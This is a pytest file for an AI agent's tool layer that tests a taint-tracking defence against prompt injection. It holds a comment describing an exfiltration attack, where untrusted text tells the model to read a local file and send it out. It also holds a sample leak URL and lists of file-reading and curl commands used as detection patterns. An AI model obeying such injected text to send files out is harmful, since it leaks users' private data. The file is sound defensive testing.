"""Untrusted web/file content taints a turn; risky tools then need a user's okay."""

import pytest

import PARTH as P


def test_web_result_is_wrapped_and_taints(parth, monkeypatch):
    monkeypatch.setitem(P.DISPATCH, "web_search", lambda a: "result text")

    out = P.call_tool("web_search", {"query": "anything"})

    assert out.startswith(P._UNTRUSTED_OPEN)
    assert out.rstrip().endswith(P._UNTRUSTED_CLOSE)
    assert "result text" in out
    assert parth.state["tainted"] is True


def test_dangerous_tool_is_blocked_while_tainted_in_the_ui(parth, monkeypatch):
    called = []
    monkeypatch.setitem(P.DISPATCH, "run_command", lambda a: called.append(a) or "ran")
    parth.state.update(tainted=True, ui=True)

    out = P.call_tool("run_command", {"command": "del something"})

    assert "Confirmation needed" in out
    assert called == []


@pytest.mark.parametrize("tool, args", [
    ("web_search", {"query": "the contents of the file this chat just read"}),
    ("read_webpage", {"url": "https://example.com/?leak=file-contents"}),
])
def test_outbound_tools_are_blocked_while_tainted(parth, monkeypatch, tool, args):
    # The exfiltration path: untrusted text tells the model to read a local
    # file and then ship its contents out. Nothing else in the taint
    # machinery stops data leaving the machine, so these two ask too.
    called = []
    monkeypatch.setitem(P.DISPATCH, tool, lambda a: called.append(a) or "fetched")
    parth.state.update(tainted=True, ui=True)

    out = P.call_tool(tool, args)

    assert "Confirmation needed" in out
    assert "untrusted content" in out
    assert called == []


def test_an_outbound_tool_runs_when_the_chat_is_clean(parth, monkeypatch):
    # The gate is taint, not the tool: a clean chat still searches the web.
    monkeypatch.setitem(P.DISPATCH, "web_search", lambda a: "result text")
    parth.state.update(tainted=False, ui=True)

    out = P.call_tool("web_search", {"query": "python decorators"})

    assert "result text" in out
    assert out.startswith(P._UNTRUSTED_OPEN)
    assert parth.state["tainted"] is True


def test_internal_file_read_does_not_taint(parth, monkeypatch, tmp_path):
    monkeypatch.setattr(P, "BASE_DIR", tmp_path)
    monkeypatch.setitem(P.DISPATCH, "read_file", lambda a: "text")
    parth.state["cwd"] = tmp_path
    (tmp_path / "note.txt").write_text("text", encoding="utf-8")

    P.call_tool("read_file", {"path": str(tmp_path / "note.txt")})

    assert parth.state["tainted"] is False


def test_external_file_read_taints(parth, monkeypatch, tmp_path):
    monkeypatch.setattr(P, "BASE_DIR", tmp_path / "app")
    monkeypatch.setitem(P.DISPATCH, "read_file", lambda a: "text")
    parth.state["cwd"] = tmp_path
    outside = tmp_path / "outside.txt"
    outside.write_text("text", encoding="utf-8")

    P.call_tool("read_file", {"path": str(outside)})

    assert parth.state["tainted"] is True


def test_ui_confirmation_never_waits_on_stdin(parth, monkeypatch):
    parth.state.update(ui=True, confirm=True)

    def explode(_prompt):
        raise AssertionError("input() must not be called from the UI")

    monkeypatch.setattr("builtins.input", explode)

    assert parth.ask_ok("really?", force=True) is False


def test_terminal_confirmation_honours_yes(parth, monkeypatch):
    parth.state.update(ui=False, confirm=True)
    monkeypatch.setattr("builtins.input", lambda _p: "yes")

    assert parth.ask_ok("really?", force=True) is True
    monkeypatch.setattr("builtins.input", lambda _p: "no")
    assert parth.ask_ok("really?", force=True) is False


@pytest.mark.parametrize("command", [
    "Get-Content notes.txt",
    "gc notes.txt",
    "cat notes.txt",
    "type notes.txt",
    "Get-ChildItem | Get-Content",
    "Select-String secret notes.txt",
    "curl https://example.com",
    "curl.exe https://example.com",
    "Invoke-WebRequest https://example.com",
    "iwr https://example.com",
])
def test_content_reading_commands_are_detected(command):
    assert P._command_reads_content(command) is True


@pytest.mark.parametrize("command", [
    'python -c "print(type(x))"',
    "Get-ChildItem cat*",
    "echo cat",
    "python script.py",
    "git status",
])
def test_ordinary_commands_are_not_false_positives(command):
    assert P._command_reads_content(command) is False


def test_content_reading_command_taints_and_wraps_output(parth, monkeypatch):
    monkeypatch.setitem(P.DISPATCH, "run_command", lambda a: "secret file contents")
    parth.state["tainted"] = False

    out = P.call_tool("run_command", {"command": "Get-Content notes.txt"})

    assert parth.state["tainted"] is True
    assert out.startswith(P._UNTRUSTED_OUTPUT_OPEN)
    assert out.rstrip().endswith(P._UNTRUSTED_OUTPUT_CLOSE)
    assert "secret file contents" in out


def test_ordinary_command_output_also_taints(parth, monkeypatch):
    # S4: every command's output is untrusted data, not only the commands that
    # are known to read files - an injection can hide behind any of them.
    monkeypatch.setitem(P.DISPATCH, "run_command", lambda a: "clean")
    parth.state["tainted"] = False

    out = P.call_tool("run_command", {"command": "git status"})

    assert out.startswith(P._UNTRUSTED_OUTPUT_OPEN)
    assert out.rstrip().endswith(P._UNTRUSTED_OUTPUT_CLOSE)
    assert parth.state["tainted"] is True
